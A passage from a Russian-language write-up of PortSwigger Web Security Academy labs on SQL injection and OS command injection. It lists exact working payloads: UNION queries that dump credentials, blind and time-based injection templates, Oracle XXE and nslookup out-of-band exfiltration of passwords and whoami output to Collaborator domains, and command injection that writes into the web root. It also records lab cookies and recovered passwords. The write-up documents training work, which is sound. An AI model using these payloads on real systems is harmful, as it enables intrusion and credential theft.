  1. На стенде `0af2002603f0487a80b31cfe00e10040.web-security-academy.net` (`part_1.md` `[45]-[46]`, `report1/image19.png`) отправлен запрос:
     ```http
     GET /filter?category='+UNION+SELECT+BANNER,+NULL+FROM+v$version-- HTTP/2
     ```
  2. Наблюдаемый результат (`report1/image19.png`): на странице выведены строки версии `Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production`, баннер `LAB Solved`.
- **Источники:** `report1` (`[p155]-[p157]`, `image19.png`), `part_1.md` (`[45]-[46]`).

### 2.9 Определение типа и версии базы данных (MySQL и Microsoft)

- **Положение в `report1`:** TOC `2.9` / тело `2.7`
- **Официальное название PortSwigger:** `SQL injection attack, querying the database type and version on MySQL and Microsoft` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-mysql-microsoft`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** В MySQL комментарий `--` без завершающего пробела вызывает синтаксическую ошибку, поэтому для отсечения хвоста запроса применяется `#` (`%23`), а версия доступна в переменной `@@version`. Цель - вывести строку версии СУБД.
- **Решение и точный Payload:**
  1. На стенде `0a3b0050039a6f6480e6174800cc009d.web-security-academy.net` (`report1` `[p159]`, `part_1.md` `[47]-[48]`) после неудач с `--` без пробела использован комментарий `#` (URL-кодированный как `%23`):
     ```http
     GET /filter?category='UNION+SELECT+@@version,NULL%23 HTTP/2
     ```
     (В адресной строке на `report1/image20.png` отображается как `'UNION SELECT @@version,NULL#`).
  2. Наблюдаемый результат (`report1/image20.png`): на странице отобразилась версия `8.0.42-0ubuntu0.20.04.1`, баннер `LAB Solved`.
- **Источники:** `report1` (`[p158]-[p160]`, `image20.png`), `part_1.md` (`[47]-[48]`).

### 2.10 Листинг содержимого базы данных (СУБД отличные от Oracle)

- **Положение в `report1`:** TOC `2.10` / тело `2.8`
- **Официальное название PortSwigger:** `SQL injection attack, listing the database contents on non-Oracle databases` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** Имена таблицы пользователей и ее столбцов случайны, поэтому их нужно перечислить через `information_schema`. Цель - найти таблицу пользователей, извлечь пароль `administrator` и войти.
- **Решение и точный Payload:**
  1. Список таблиц (`report1` `[p162]`, `part_1.md` `[49]-[50]`):
     ```http
     GET /filter?category='+UNION+SELECT+table_name,NULL+FROM+information_schema.tables-- HTTP/2
     ```
     В списке найдена таблица `users_vmowcl`.
  2. Список столбцов этой таблицы (`report1/image21.png`):
     ```http
     GET /filter?category='+UNION+SELECT+column_name,NULL+FROM+information_schema.columns+WHERE+table_name='users_vmowcl'-- HTTP/2
     ```
     На скриншоте `report1/image21.png` видны столбцы `password_tqhrgt`, `username_jmejtv`, `email`.
  3. Извлечение данных (`report1/image22.png`):
     ```http
     GET /filter?category='+UNION+SELECT+username_jmejtv,+password_tqhrgt+FROM+users_vmowcl-- HTTP/2
     ```
     В выдаче получены учетные данные `administrator` / `602ucd9vg5oila7ibt77`.
  4. Выполнен вход под `administrator`. Статус - Solved (подтверждено счетчиком `report1/image32.png`).
- **Источники:** `report1` (`[p161]-[p167]`, `image21.png`, `image22.png`, `image32.png`), `part_1.md` (`[49]-[50]`).

### 2.11 Листинг содержимого базы данных (Oracle)

- **Положение в `report1`:** TOC `2.11` / тело `2.9`
- **Официальное название PortSwigger:** `SQL injection attack, listing the database contents on Oracle` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** В Oracle метаданные таблиц и столбцов находятся в системных представлениях `all_tables` и `all_tab_columns`, а имена объектов хранятся в верхнем регистре. Цель - найти случайные имена таблицы и столбцов, вытащить пароль `administrator` и войти.
- **Решение и точный Payload:**
  1. Получение списка таблиц (`part_1.md` `[51]-[52]`):
     ```http
     GET /filter?category='+UNION+SELECT+table_name,NULL+FROM+all_tables-- HTTP/2
     ```
     Обнаружена таблица `USERS_CDVEIQ`.
  2. Получение списка столбцов таблицы `USERS_CDVEIQ`:
     ```http
     GET /filter?category='+UNION+SELECT+column_name,NULL+FROM+all_tab_columns+WHERE+table_name='USERS_CDVEIQ'-- HTTP/2
     ```
     Найдены столбцы `USERNAME_YYZREZ` и `PASSWORD_JEDRSX`.
  3. Извлечение учетных записей (`report1/image23.png`):
     ```http
     GET /filter?category='+UNION+SELECT+USERNAME_YYZREZ+,PASSWORD_JEDRSX+FROM+USERS_CDVEIQ-- HTTP/2
     ```
     На скриншоте `report1/image23.png` отображены пары с паролем для `administrator`: `azghg30lxq6f22jujj4v`.
  4. Выполнен вход под `administrator` на стенде `0ae5008e03bdb840820c97c800f90021.web-security-academy.net` (`report1/image24.png` - `Your username is: administrator`, баннер `LAB Solved`).
- **Источники:** `report1` (`[p168]-[p173]`, `image23.png`, `image24.png`), `part_1.md` (`[51]-[52]`).

### 2.12 Слепая SQL-инъекция с условными ответами приложения

- **Положение в `report1`:** TOC `2.12` / тело `2.13`
- **Официальное название PortSwigger:** `Blind SQL injection with conditional responses` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** Приложение подставляет cookie `TrackingId` в SQL-запрос; результаты запроса не выводятся, но при истинности условия в HTML отображается строка `"Welcome back"`. Цель - посимвольно подобрать пароль `administrator` и войти.
- **Решение и точный Payload:**
  1. На первом инстансе `0a19000003fc17fe8185265b001e007b.web-security-academy.net` (`report1/image28.png`) попытка перебора через Burp Intruder завершилась ошибкой `404` из-за истечения времени жизни лабы.
  2. На новом инстансе `0a7200bf0405f55781d6cbc7007b003a.web-security-academy.net` (`report1/image29.png`, `part_1.md` `[57]-[105]`) применен локальный Python-скрипт solve_blind.py (создан `2026-10-13T16:13:41Z`, обновлен `2026-10-14T08:58:12Z` в логе `252c7dc1`):
     - Значения кук в скрипте: `TRACKING_ID = "s9UqGrMqjuvuy1zp"`, `SESSION = "tkjV6h6LD5J2zVybs5zgowRnVlhWhiJ0"`.
     - Шаблон payload в `Cookie: TrackingId=...`:
       ```sql
       s9UqGrMqjuvuy1zp' AND (SELECT SUBSTRING(password,{pos},1) FROM users WHERE username='administrator')='{c}
       ```
       (Примечание: закрывающая кавычка в SQL отсечена в коде `solve_blind.py` именно как `='{c}` без хвостового `'--` / с автодополнением в запросе, при `if "Welcome back" in html:` символ фиксировался).
  3. Наблюдаемый результат (`part_1.md` `[102]-[105]`): скрипт восстановил 20-символьный пароль `vnketaae5do0ivgga5x2`. Выполнен вход под `administrator`. Статус - Solved (подтверждено счетчиком `report1/image32.png`).
- **Источники:** `report1` (`[p187]-[p193]`, `image28.png`, `image29.png`, `image32.png`), [ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md) (`part_1.md` `[57]-[105]`), solve_blind.py.

### 2.13 Слепая SQL-инъекция с вызовом условных ошибок базы

- **Положение в `report1`:** TOC `2.13` / тело `2.14`
- **Официальное название PortSwigger:** `Blind SQL injection with conditional errors` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** Изменения результата SQL-запроса не меняют HTML-ответ при успехе, но необработанная ошибка базы данных (деление на ноль в Oracle) вызывает статус `HTTP 500`. Цель - использовать `CASE WHEN ... THEN TO_CHAR(1/0) ELSE '' END` для посимвольного подбора пароля `administrator`.
- **Решение и точный Payload:**
  1. На инстансе `0a9e00530332c6d180be3543004400e3.web-security-academy.net` (`report1/image30.png`, `part_1.md` `[82]-[87]`, `[106]-[114]`) применен локальный скрипт solve_oracle_blind.py (создан и запущен `2026-10-14T09:03:48Z..09:03:58Z` в логе `252c7dc1`):
     - Куки в скрипте: `TID = "xcoU4OOD0SOEU88N"`, `SID = "5wcbDmWFbIMpuWkFSrh4bxuMIXLUIio7"`.
     - Алфавит перебора: `string.digits + string.ascii_lowercase + string.ascii_uppercase`.
     - Шаблон payload в `Cookie: TrackingId=...`:
       ```sql
       xcoU4OOD0SOEU88N'||(SELECT CASE WHEN SUBSTR(password,{pos},1)='{c}' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
       ```
     - Оракул истинности: перехват исключения HTTP с `code == 500` (ошибка Oracle `ORA-01476`).
  2. Наблюдаемый результат (`part_1.md` `[114]`): скрипт извлек пароль `bdqavfdt429wt3bpdrtu`. Выполнен вход под `administrator`. Статус - Solved (подтверждено счетчиком `report1/image32.png`).
- **Источники:** `report1` (`[p194]-[p200]`, `image30.png`, `image32.png`), [ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md) (`part_1.md` `[82]-[87]`, `[106]-[114]`), solve_oracle_blind.py.

### 2.14 SQL-инъекция с явным выводом ошибок базы данных

- **Положение в `report1`:** TOC `2.14` / тело `2.15`
- **Официальное название PortSwigger:** `Visible error-based SQL injection` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based`
- **Статус:** Решена в `report1` (без скриншота в `report1.docx`, подтверждено перепиской и счетчиком дашборда `image32.png`)
- **Суть уязвимости и цель:** Ошибка приведения типа PostgreSQL (`CAST(... AS int)`) выводит в тексте исключения саму нечисловую строку, а на длину cookie `TrackingId` наложено ограничение. Цель - сократить подзапрос до лимита символов и получить пароль `administrator` в тексте ошибки.
- **Решение и точный Payload:**
  1. На стенде `0a4900ab034488ea814320ae00be004d.web-security-academy.net` (`part_1.md` `[115]-[127]`, [ag_bbeca2be_sqli_cast_side_question.md](./exported_chats/ag_bbeca2be_sqli_cast_side_question.md)) первоначальная попытка `TrackingId=' AND 1=CAST((SELECT password FROM users WHERE username='administrator') AS int)--` не сработала по трем причинам: отправка на WebSocket `/academyLabHeader` вместо `GET /`, усечение длинного payload на уровне приложения и порядок вычисления `AND` при невалидном первом операнде.
  2. Использован укороченный payload в `Cookie: TrackingId=...` на `GET /` (пустое/фиктивное значение перед кавычкой, чтобы не превысить лимит длины и дойти до `CAST`):
     ```http
     Cookie: TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
     ```
     (В пояснении [ag_bbeca2be_sqli_cast_side_question.md](./exported_chats/ag_bbeca2be_sqli_cast_side_question.md) также разобран эквивалентный вариант `TrackingId=x' OR 1=CAST((SELECT password FROM users LIMIT 1) AS int)--`).
  3. Наблюдаемый результат (`part_1.md` `[125]`): в тексте ответа PostgreSQL вывел ошибку `ERROR: invalid input syntax for type integer: "inqiq670p5xph14nhfcy"`.
  4. Выполнен вход под `administrator` с паролем `inqiq670p5xph14nhfcy`. Статус - Solved (подтверждено счетчиком `report1/image32.png`).
- **Источники:** `report1` (`[p201]-[p205]`, `image32.png`), [ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md) (`part_1.md` `[115]-[127]`), [ag_bbeca2be_sqli_cast_side_question.md](./exported_chats/ag_bbeca2be_sqli_cast_side_question.md).

### 2.15 Слепая SQL-инъекция с задержкой по времени

- **Положение в `report1`:** TOC `2.15` / тело `2.16`
- **Официальное название PortSwigger:** `Blind SQL injection with time delays` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/blind/lab-time-delays`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** Ни результат, ни ошибки SQL-запроса не отражаются в HTTP-ответе. Цель - вызвать 10-секундную задержку ответа с помощью `pg_sleep(10)`.
- **Решение и точный Payload:**
  1. На стенде `0a3f006204d16a578016122b0013002a.web-security-academy.net` (`part_1.md` `[128]-[133]`, `report1` `[p208]`) стековые запросы через `;` не сработали.
  2. Использована строковая конкатенация `||` в `Cookie: TrackingId=...` на `GET /`:
     ```http
     Cookie: TrackingId=ScLlG7XoVI8QjnNk'||pg_sleep(10)--
     ```
  3. Наблюдаемый результат (`report1/image31.png`): ответ пришел с 10-секундной задержкой, баннер `LAB Solved`.
- **Источники:** `report1` (`[p206]-[p210]`, `image31.png`), `part_1.md` (`[128]-[133]`).

### 2.16 Слепая SQL-инъекция с задержкой по времени и извлечением данных

- **Положение в `report1`:** TOC `2.16` / тело `2.17`
- **Официальное название PortSwigger:** `Blind SQL injection with time delays and information retrieval` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval`
- **Статус:** Решена в `report1` (без скриншота и без записанного итогового пароля в отчете/чате; факт закрытия подтвержден счетчиком `report1/image32.png`)
- **Суть уязвимости и цель:** Условное выполнение `pg_sleep(...)` внутри stacked query позволяет по времени отклика определять символы пароля. Цель - извлечь пароль `administrator` и войти.
- **Решение и точный Payload:**
  1. В `report1` (`[p212]-[p214]`) и `part_1.md` (`[134]-[135]`) зафиксирован шаблон payload в cookie `TrackingId` со стековым запросом (2 секунды сна для ускорения перебора в 8-поточном Python-скрипте, проверявшем условие `time.time() - t0 >= 1.8`):
     ```http
     Cookie: TrackingId=<id>'%3BSELECT+CASE+WHEN+(SUBSTRING(password,1,1)='a')+THEN+pg_sleep(2)+ELSE+pg_sleep(0)+END+FROM+users+WHERE+username='administrator'--;
     ```
  2. Конкретный извлеченный пароль и скриншот `Solved` в `report1` не сохранены, но математика счетчика на `report1/image32.png` (`16/173 Practitioner`) подтверждает, что в `report1` из всех 16 Practitioner-лаб SQLi не решена была только одна (`2.18` / тело `2.19`).
- **Источники:** `report1` (`[p211]-[p214]`, `image32.png`), `part_1.md` (`[134]-[135]`).

### 2.17 Слепая SQL-инъекция с внеполосным сетевым взаимодействием

- **Положение в `report1`:** TOC `2.17` / тело `2.18`
- **Официальное название PortSwigger:** `Blind SQL injection with out-of-band interaction` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band`
- **Статус:** Решена в `report1` (без скриншота в `report1.docx`, подтверждено перепиской и счетчиком `report1/image32.png`)
- **Суть уязвимости и цель:** Обработка `TrackingId` выполняется асинхронно на сервере Oracle, и ни ответы, ни задержки не видны в основном HTTP-потоке. Цель - инициировать DNS-запрос к `*.burpcollaborator.net` через XML External Entity внутри `EXTRACTVALUE(xmltype(...))`.
- **Решение и точный Payload:**
  1. В `part_1.md` (`[136]-[148]`, `[163]-[166]`) и `report1` (`[p216]`) зафиксирован рабочий payload в `Cookie: TrackingId=...`:
     ```http
     Cookie: TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//ebalrotportswigger123.burpcollaborator.net/">+%25remote%3b]>'),'/l')+FROM+dual--
     ```
  2. Поскольку в этой работе платформе достаточно самого факта исходящего DNS-запроса на домен `*.burpcollaborator.net`, задание засчиталось без Burp Suite Professional (подтверждено `part_1.md` `[163]-[166]` и счетчиком `report1/image32.png`).
- **Источники:** `report1` (`[p215]-[p216]`, `image32.png`), `part_1.md` (`[136]-[148]`, `[163]-[166]`).

### 2.18 Слепая SQL-инъекция с внеполосной утечкой данных

- **Положение в `report1`:** TOC `2.18` / тело `2.19` ("Это слишком платно")
- **Положение в `report3_paid`:** раздел `Paid Zone` (`[p162]-[p166]`), пункт `2.18 Lab: Blind SQL injection with out-of-band data exfiltration`
- **Официальное название PortSwigger:** `Blind SQL injection with out-of-band data exfiltration` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration`
- **Статус:** Пропущена в `report1` (отсутствовал Burp Pro Collaborator), решена в `report3_paid` (`01.12.2026`)
- **Суть уязвимости и цель:** Асинхронный SQL-запрос в Oracle выполняется без возврата данных в HTTP-ответ, но позволяет подставить результат подзапроса в префикс доменного имени внешнего DNS-запроса через `EXTRACTVALUE(xmltype(...))`. Цель - эксфильтровать пароль `administrator` в поддомене Collaborator и войти в аккаунт.
- **Решение и точный Payload:**
  1. **Попытка в период `report1` (`15.10.2026`, `part_1.md` `[154]-[162]`):** на стенде `0a3100a0043a6d82808a086900f700d4.web-security-academy.net` тестировался сторонний OAST-сервис `interactsh` (`pkdncjnqimjbmyscepbusw17yn74pfjtm.oast.fun`), однако PortSwigger блокирует исходящие обращения на сторонние домены, поэтому в `report1` (`[p218]`) лабораторная помечена как `"Это слишком платно, мы такое не делаем"` (`report1/image32.png` - `16/173 Practitioner`).
  2. **Решение в `report3_paid` (`01.12.2026`, `part_3.md` `[633]-[692]`, `reports_mapped.txt` `[p162]-[p166]`):** активирован 1-месячный триал Burp Suite Professional с модулем Collaborator (домен `bix37hx4so6al1f7vo8z1fmo2f86w9ky.oastify.com`) на стенде `0ab400a60461d2328040081b00a6005c.web-security-academy.net`.
  3. В ходе отладки (`part_3.md` `[661]-[674]`) были исправлены пропущенный префикс `http://`, отсутствующий комментарий `--` в конце и пропущенная точка перед доменом Collaborator. Итоговый рабочий запрос в `Cookie: TrackingId=...`:
     ```http
     Cookie: TrackingId='||EXTRACTVALUE(xmltype('<!DOCTYPE%20root%20[%20<!ENTITY%20%25%20remote%20SYSTEM%20"http://'||(SELECT%20password%20FROM%20users%20WHERE%20username='administrator')||'.bix37hx4so6al1f7vo8z1fmo2f86w9ky.oastify.com">%20%25remote%3B%20]>'),'/l')--
     ```
  4. Наблюдаемый результат: в Burp Collaborator зафиксирован DNS-запрос, в поддомене которого содержался пароль `administrator`, после чего выполнен вход в учетную запись администратора и получен статус `LAB Solved` (`report3_paid/image25.png`).
- **Источники:** `report1` (`[p217]-[p218]`, `image32.png`), [ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md) (`part_1.md` `[154]-[162]`, `part_3.md` `[633]-[692]`), `report3_paid` (`[p162]-[p166]`, `image24.png`, `image25.png`, `image33.png`).

### 2.19 Обход фильтров SQL-инъекции через XML-кодирование сущностей (дубль в оглавлении `report1`)

- **Статус:** Дубль пункта оглавления `report1` (сгенерирован при сборке оглавления в `part_2.md` `[263]-[264]` от `16.10.2026`).
- **Разбор расхождения:**
  - Заголовок `2.19` в оглавлении `report1` относится к той же лабораторной `SQL injection with filter bypass via XML encoding`, которая уже решена и описана в пункте `2.3`.
  - В основном тексте `report1` под номером `2.19` фактически размещена пропущенная платная лабораторная `Blind SQL injection with out-of-band data exfiltration` (`report1/image32.png`), перенесенная затем в `report3_paid` под номер `2.18`.
- **Источники:** `report1` (TOC `[p48]`, тело `[p217]-[p218]`, `image32.png`), [ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md) (`part_2.md` `[263]-[264]`), [codex_2026-11-29_01a2266d_missing_labs_audit.md](./exported_chats/codex_2026-11-29_01a2266d_missing_labs_audit.md).

---

## Блок 3. OS Command Injection (3.1 - 3.5)

Лабораторные `3.1`-`3.4` решены в `report1` (`09-10.10.2026`), лабораторная `3.5` была пропущена как платная в `report1` (с серией локальных проверок в скриптах `test_*.py`) и успешно закрыта в `report3_paid` (`03.12.2026`).

### 3.1 Внедрение команд ОС, базовый случай

- **Положение в `report1`:** `3.1` (в черновом диалоге `part_1.md` `[179]-[180]` ошибочно упоминалась как `3.2`, в отчете исправлено на `3.1`)
- **Официальное название PortSwigger:** `OS command injection, simple case` (`APPRENTICE`)
- **URL:** `https://portswigger.net/web-security/os-command-injection/lab-simple`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** Аргументы проверки остатков передаются в системную оболочку без фильтрации разделителей команд. Цель - выполнить `whoami` и вывести имя текущего пользователя ОС в ответе.
- **Решение и точный Payload:**
  1. На стенде `0a4100b80364831685764004006e00dd.web-security-academy.net` (`report1/image33.png`) отправлен запрос `POST /product/stock` с телом:
     ```text
     productId=3&storeId=1|whoami
     ```
  2. Наблюдаемый результат (`report1/image33.png`): ответ `HTTP/2 200 OK` (`Content-Type: text/plain`) вернул строку `peter-myTvry`. Лабораторная засчитана.
- **Источники:** `report1` (`[p219]-[p223]`, `image33.png`), `part_1.md` (`[179]-[180]`).

### 3.2 Слепое внедрение команд ОС с задержкой по времени

- **Положение в `report1`:** `3.2`
- **Официальное название PortSwigger:** `Blind OS command injection with time delays` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** Форма обратной связи передает значения полей в shell-команду, вывод которой не возвращается в HTTP-ответе. Цель - подтвердить инъекцию 10-секундной задержкой ответа через `ping`.
- **Решение и точный Payload:**
  1. На стенде `0a09007c03507c9980892147008700b3.web-security-academy.net` (`report1/image34.png`) в форму `POST /feedback/submit` передан payload в параметре `email`:
     ```text
     csrf=i6Yxavzq40A1VDqmXYAAxnr9zRITTFWo&name=1&email=1%401.1||ping+-c+10+127.0.0.1||&subject=1&message=1
     ```
  2. Наблюдаемый результат: запрос выполнился с задержкой около 10 секунд, баннер `LAB Solved` (`report1/image35.png`).
- **Источники:** `report1` (`[p224]-[p228]`, `image34.png`, `image35.png`), `part_1.md`.

### 3.3 Слепое внедрение команд ОС с перенаправлением вывода в файл

- **Положение в `report1`:** `3.3`
- **Официальное название PortSwigger:** `Blind OS command injection with output redirection` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/os-command-injection/lab-blind-output-redirection`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** Вывод команды формы обратной связи не попадает в ответ, но каталог статических изображений `/var/www/images/` доступен для записи процессу веб-приложения и раздается через `/image?filename=...`. Цель - записать вывод `whoami` в файл и прочитать его по HTTP.
- **Решение и точный Payload:**
  1. На стенде `0a7800050396b2af801e6daf008300cf.web-security-academy.net` (`part_1.md` `[181]-[186]`) отправлен запрос `POST /feedback/submit`:
     ```text
     csrf=WbE704LkJGo2txi623Q6ruq5QgNf9gsj&name=1&email=1%401.1||whoami>/var/www/images/output.txt||&subject=1&message=1
     ```
  2. Прочитан созданный файл через эндпоинт выдачи картинок:
     ```http
     GET /image?filename=output.txt HTTP/2
     ```
  3. Наблюдаемый результат (`report1/image36.png`): ответ вернул содержимое `peter-LIHR9O`. Лабораторная решена.
- **Источники:** `report1` (`[p229]-[p233]`, `image36.png`), `part_1.md` (`[181]-[186]`).

### 3.4 Слепое внедрение команд ОС с внеполосным сетевым взаимодействием

- **Положение в `report1`:** `3.4`
- **Официальное название PortSwigger:** `Blind OS command injection with out-of-band interaction` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band`
- **Статус:** Решена в `report1`
- **Суть уязвимости и цель:** Команда ОС запускается асинхронно без возврата результата и без доступной для записи веб-директории. Цель - инициировать DNS-запрос к `*.burpcollaborator.net` с помощью `nslookup`.
- **Решение и точный Payload:**
  1. На стенде `0ad400f6039ced05818a3ef500ac0005.web-security-academy.net` (`report1/image37.png`) в запрос `POST /feedback/submit` подставлен payload в `email`:
     ```text
     csrf=dGlLZIVaXXiBlgKP16HNEl2bCzcGFcFg&name=1&email=test@test.com||nslookup+test12345.burpcollaborator.net||&subject=1&message=1
     ```
  2. Наблюдаемый результат (`report1/image37.png`): сервер ответил `HTTP/2 200 OK` с пустым JSON `{}`, а на стороне стенда сработал триггер DNS-обращения к `burpcollaborator.net` без необходимости читать сам ответ в Burp Pro. Статус - Solved.
- **Источники:** `report1` (`[p234]-[p238]`, `image37.png`), `part_1.md`.

### 3.5 Слепое внедрение команд ОС с внеполосной эксфильтрацией данных

- **Положение в `report1`:** `3.5` ("3.5 платно дизлайк")
- **Положение в `report3_paid`:** раздел `Paid Zone` (`[p168]-[p170]`), пункт `3.5 Lab: Blind OS command injection with out-of-band data exfiltration`
- **Официальное название PortSwigger:** `Blind OS command injection with out-of-band data exfiltration` (`PRACTITIONER`)
- **URL:** `https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band-data-exfiltration`
- **Статус:** Пропущена в `report1` (`15.10.2026`), решена в `report3_paid` (`03.12.2026`)
- **Суть уязвимости и цель:** При асинхронной обработке поля формы единственным каналом вывода является подстановка результата команды `whoami` в поддомен DNS-запроса к серверу Collaborator. Цель - получить точное имя системного пользователя (с уникальным суффиксом) и отправить его в `Submit solution`.
- **Решение и точный Payload:**
  1. **Попытки в период `report1` без Burp Pro (`15.10.2026`):** в рабочей директории остались скрипты, созданные подряд `2026-10-15T11:37:49Z..11:40:38Z` (в интервале между `part_1.md` `[197]` и `[198]`, `test_find.py` также повторно проверялся `2026-11-29`) для инстанса `3.5` (`0a9400b50356d96880384e72001600b3.web-security-academy.net`) вместе с cookies.txt (`session=b224IqBIivNjOacxMkbG7Q1MuNQwLdrz`) и dns_cookie.txt (`www.dnslog.cn`):
     - test_sleep.py: проверка задержки `'email': '1@1.com||sleep 5||'` в `POST /feedback/submit`;
     - test_find.py: попытка найти каталог статики и записать файл `cmd = 'find / -name shop.svg 2>/dev/null | head -n 1 | while read f; do whoami > $(dirname $f)/mywhoami.txt; chmod 644 $(dirname $f)/mywhoami.txt; done'`, `payload = f'||{cmd}||'` с проверкой `/resources/images/mywhoami.txt`, `/resources/mywhoami.txt`, `/mywhoami.txt`;
     - test_submit.py и check_lab.py: попытка угадать ответ отправкой `answer=peter` на `POST /submitSolution` (не сработало из-за случайного суффикса после `peter-`).
     В отчете `report1` (`[p239]`) лабораторная оставлена нерешенной с комментарием `"3.5 платно дизлайк"`.
  2. **Решение в `report3_paid` (`03.12.2026`, `part_3.md` `[693]-[727]`, `reports_mapped.txt` `[p168]-[p170]`):** с триалом Burp Suite Professional и Collaborator-доменом `betv8pbf6p10xo6nmf1py4jqwh28q1eq.oastify.com` на стенде `0a6c00e80370334a81462a4e00cd00f3.web-security-academy.net`:
     - Первый вариант `[709]` (`1%401.1%26%26nslookup+$(whoami)...%26`) был скорректирован по подсказке `[711]` на конструкцию с разделителем `&`, подстановкой команды (обратные кавычки или `$()`) и завершающим комментарием `#` (шаблон `+%26+nslookup+...+%23`, справочная форма PortSwigger в `email`: ``1@1.1 & nslookup `whoami`.betv8pbf6p10xo6nmf1py4jqwh28q1eq.oastify.com #`` с URL-кодированием `&`, пробелов и `#`).
  3. Наблюдаемый результат (`part_3.md` `[712]`): в `2026-Dec-03 11:26:53.251 UTC` с IP-адреса `34.242.153.241:65197` в Burp Collaborator пришел DNS-запрос типа `A` для домена:
     ```text
     peter-NBLgRI.betv8pbf6p10xo6nmf1py4jqwh28q1eq.oastify.com
     ```
  4. Строка `peter-NBLgRI` отправлена через `Submit solution`. Наблюдаемый результат (`report3_paid/image26.png`): баннер `LAB Solved`.
- **Источники:** `report1` (`[p239]-[p240]`), `report3_paid` (`[p168]-[p170]`, `image26.png`), [ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md) (`part_1.md` `[195]-[198]`, `part_3.md` `[693]-[727]`), локальные файлы test_sleep.py, test_find.py, test_submit.py, check_lab.py, cookies.txt, dns_cookie.txt.

---

## Артефакты и скрипты в рабочей директории (Блоки 1-3)

| Файл / каталог | Назначение и лабораторная |
| :--- | :--- |
| dump_git.py, lab_repo/ | Выгрузка `/.git/` со стенда `0a2600ba0325789b808c677500fe007c.web-security-academy.net` для лабы `1.5` (создан `2026-10-03T12:50:46Z`, запущен `12:56:50Z..12:56:53Z`; раскрытие `ADMIN_PASSWORD=gfyyc7d1hm8u8lztwv1n` в коммите `99d9d77074cc6a9130f6eeaf8809dd1e6d54212b`). |
| solve_blind.py | Посимвольный перебор пароля `administrator` по ответу `"Welcome back"` для лабы `2.12` (тело `2.13`, создан `2026-10-13T16:13:41Z`, обновлен `2026-10-14T08:58:12Z`), стенд `0a7200bf0405f55781d6cbc7007b003a.web-security-academy.net`. |
| solve_oracle_blind.py | Посимвольный перебор пароля `administrator` по коду `500` (`TO_CHAR(1/0)`) в Oracle для лабы `2.13` (тело `2.14`, создан и запущен `2026-10-14T09:03:48Z..09:03:58Z`), стенд `0a9e00530332c6d180be3543004400e3.web-security-academy.net`. |
| test_sleep.py, test_find.py, test_submit.py, check_lab.py, cookies.txt, dns_cookie.txt | Эксперименты `15.10.2026` (`11:37:49Z..11:40:38Z`, повторная проверка `test_find.py` `2026-11-29`) по решению лабы `3.5` на стенде `0a9400b50356d96880384e72001600b3.web-security-academy.net` без Burp Pro Collaborator (через `sleep 5`, поиск пути к `shop.svg`, `www.dnslog.cn` и проверку `answer=peter`). |


---

# Блоки 4-6: Обход путей, загрузка файлов и XSS (лабораторные 4.1-4.6, 5.1-5.7, 6.1-6.30)

## Общая сводка и перекрестные аномалии источников

Данный раздел объединяет 43 лабораторные работы PortSwigger Web Security Academy из трех блоков:
- Блок 4: Directory / Path Traversal (`4.1`-`4.6`, 6 лабораторных) - вошел в `report1`.
- Блок 5: File Upload Vulnerabilities (`5.1`-`5.7`, 7 лабораторных) - вошел в `report1`.
- Блок 6: Cross-site Scripting / XSS (`6.1`-`6.30`, 30 лабораторных) - вошел в позднюю копию `report1` (строки `p309-p431`) и в `report2` (основной отчет блока); задания `6.25` и `6.26` дополнительно оформлены и подтверждены в платной зоне `report3` / `report3_paid`.

### Прогресс на скриншотах дашборда
1. Конец Блока 5 (`report1/image58.png`, дублируется как старт Блока 6 в `report2/image1.png`): `10/61 Apprentice`, `28/173 Practitioner`, `1/39 Expert`, всего 39 лабораторных (`14%`).
